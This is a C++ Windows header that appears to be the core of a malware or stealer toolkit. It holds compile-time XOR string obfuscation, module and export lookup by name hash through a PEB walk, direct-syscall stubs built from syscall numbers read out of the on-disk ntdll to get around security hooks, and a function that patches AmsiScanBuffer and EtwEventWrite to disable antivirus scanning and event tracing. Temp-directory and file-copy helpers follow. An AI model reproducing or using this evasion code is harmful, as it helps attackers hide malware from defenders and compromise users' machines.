#pragma once
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <cstdint>
#include <cstring>
#include <cctype>
#pragma comment(lib,"bcrypt.lib")
#pragma comment(lib,"crypt32.lib")
#pragma comment(lib,"ole32.lib")
#pragma comment(lib,"shell32.lib")
#pragma comment(lib,"winhttp.lib")
#pragma comment(lib,"advapi32.lib")

/* ---- compile-time string obfuscation: no plaintext in .rdata ---- */
template<size_t N, uint32_t S>
struct XorLit {
    char b[N];
    constexpr XorLit(const char (&s)[N]) : b{} {
        for (size_t i = 0; i < N; i++) b[i] = s[i] ^ (char)((S * 131u + i * 17u) & 0xFF);
    }
};
#define XSEED(s,n) ([]() -> const char* { constexpr uint32_t S=(uint32_t)(n); \
    static XorLit<sizeof(s),S> o(s); static char c[sizeof(s)]; \
    memcpy(c,o.b,sizeof(s)); for(size_t i=0;i<sizeof(s);i++) \
    c[i]^=(char)((S*131u+i*17u)&0xFF); return c; }())
#define X(s) XSEED(s, __COUNTER__*2654435761u + __LINE__)

/* ---- FNV-1a for module/export name hashing ---- */
constexpr uint32_t H(const char* s, uint32_t h = 0x811c9dc5u) {
    return *s ? H(s + 1, (h ^ (uint8_t)*s) * 0x01000193u) : h;
}

typedef struct _MYLDR {
    LIST_ENTRY InLoadOrderLinks, InMemoryOrderLinks, InInitializationOrderLinks;
    PVOID DllBase, EntryPoint; ULONG SizeOfImage;
    UNICODE_STRING FullDllName, BaseDllName;
} MYLDR;

inline HMODULE modByHash(uint32_t h) {
    auto* peb = (PPEB)__readgsqword(0x60);
    auto* l = &peb->Ldr->InMemoryOrderModuleList;
    for (auto* e = l->Flink; e != l; e = e->Flink) {
        auto* d = CONTAINING_RECORD(e, MYLDR, InMemoryOrderLinks);
        if (!d->BaseDllName.Buffer) continue;
        std::string n;
        for (USHORT i = 0; i < d->BaseDllName.Length / 2; i++)
            n += (char)tolower((char)d->BaseDllName.Buffer[i]);
        if (H(n.c_str()) == h) return (HMODULE)d->DllBase;
    }
    return nullptr;
}

inline void* procByHash(HMODULE m, uint32_t h) {
    auto* b = (uint8_t*)m;
    auto* nt = (IMAGE_NT_HEADERS*)(b + ((IMAGE_DOS_HEADER*)b)->e_lfanew);
    auto* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir->VirtualAddress) return nullptr;
    auto* ex = (IMAGE_EXPORT_DIRECTORY*)(b + dir->VirtualAddress);
    auto* nm = (DWORD*)(b + ex->AddressOfNames);
    auto* od = (WORD*)(b + ex->AddressOfNameOrdinals);
    auto* fn = (DWORD*)(b + ex->AddressOfFunctions);
    for (DWORD i = 0; i < ex->NumberOfNames; i++)
        if (H((char*)(b + nm[i])) == h) return b + fn[od[i]];
    return nullptr;
}

/* ---- direct syscalls via on-disk ntdll SSN extraction (Hell's Gate) ---- */
namespace sc {
    inline void* stub(uint32_t ssn) {
        auto* p = (uint8_t*)VirtualAlloc(0, 32, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        uint8_t c[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0x0F,0x05, 0xC3 };
        *(uint32_t*)(c + 4) = ssn;
        memcpy(p, c, sizeof(c));
        return p;
    }
    inline uint32_t ssn(const char* name) {
        HANDLE f = CreateFileA(X("C:\\Windows\\System32\\ntdll.dll"), GENERIC_READ,
            FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
        if (f == INVALID_HANDLE_VALUE) return 0;
        DWORD sz = GetFileSize(f, 0);
        std::vector<uint8_t> buf(sz);
        DWORD r; ReadFile(f, buf.data(), sz, &r, 0); CloseHandle(f);
        auto* b = buf.data();
        auto* nt = (IMAGE_NT_HEADERS*)(b + ((IMAGE_DOS_HEADER*)b)->e_lfanew);
        auto* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        auto* ex = (IMAGE_EXPORT_DIRECTORY*)(b + dir->VirtualAddress);
        auto* nm = (DWORD*)(b + ex->AddressOfNames);
        auto* od = (WORD*)(b + ex->AddressOfNameOrdinals);
        auto* fn = (DWORD*)(b + ex->AddressOfFunctions);
        for (DWORD i = 0; i < ex->NumberOfNames; i++) {
            if (strcmp((char*)(b + nm[i]), name)) continue;
            uint8_t* p = b + fn[od[i]];
            for (int k = 0; k < 24; k++)                 // skip hooks, find B8 xx xx xx xx
                if (p[k] == 0xB8) return *(uint32_t*)(p + k + 1);
            return 0;
        }
        return 0;
    }
}

typedef NTSTATUS(NTAPI* pNtAlloc)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* pNtProt)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS(NTAPI* pNtWrite)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* pNtThread)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, PVOID);

/* ---- AMSI + ETW patch ---- */
inline void patchAmsi() {
    HMODULE a = LoadLibraryA(X("amsi.dll"));
    if (a) {
        void* p = GetProcAddress(a, X("AmsiScanBuffer"));
        if (p) {
            DWORD o; VirtualProtect(p, 8, PAGE_EXECUTE_READWRITE, &o);
            uint8_t r[] = { 0xB8,0x57,0x00,0x07,0x80, 0xC3 };   // mov eax,E_INVALIDARG; ret
            memcpy(p, r, sizeof(r));
            VirtualProtect(p, 8, o, &o);
        }
    }
    HMODULE n = GetModuleHandleA(X("ntdll.dll"));
    if (n) {
        void* e = GetProcAddress(n, X("EtwEventWrite"));
        if (e) {
            DWORD o; VirtualProtect(e, 2, PAGE_EXECUTE_READWRITE, &o);
            uint8_t r[] = { 0xC3,0x90 };                        // ret
            memcpy(e, r, 2);
            VirtualProtect(e, 2, o, &o);
        }
    }
}

/* ---- helpers ---- */
inline std::string narrow(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, 0, 0, 0, 0);
    std::string s(n - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, &s[0], n, 0, 0);
    return s;
}
inline std::wstring env(const wchar_t* v) {
    wchar_t b[MAX_PATH * 2]; DWORD n = ExpandEnvironmentStringsW(v, b, MAX_PATH * 2);
    return n && n <= MAX_PATH * 2 ? std::wstring(b, n - 1) : std::wstring();
}
inline bool exists(const std::wstring& p) {
    return GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES;
}
inline std::wstring tmpdir() {
    wchar_t b[MAX_PATH]; GetTempPathW(MAX_PATH, b);
    std::wstring d = std::wstring(b) + L"~" + std::to_wstring(GetTickCount64() % 100000);
    CreateDirectoryW(d.c_str(), 0); return d;
}
inline bool copyTo(const std::wstring& from, const std::wstring& to) {
    return CopyFileW(from.c_str(), to.c_str(), FALSE) != 0;
}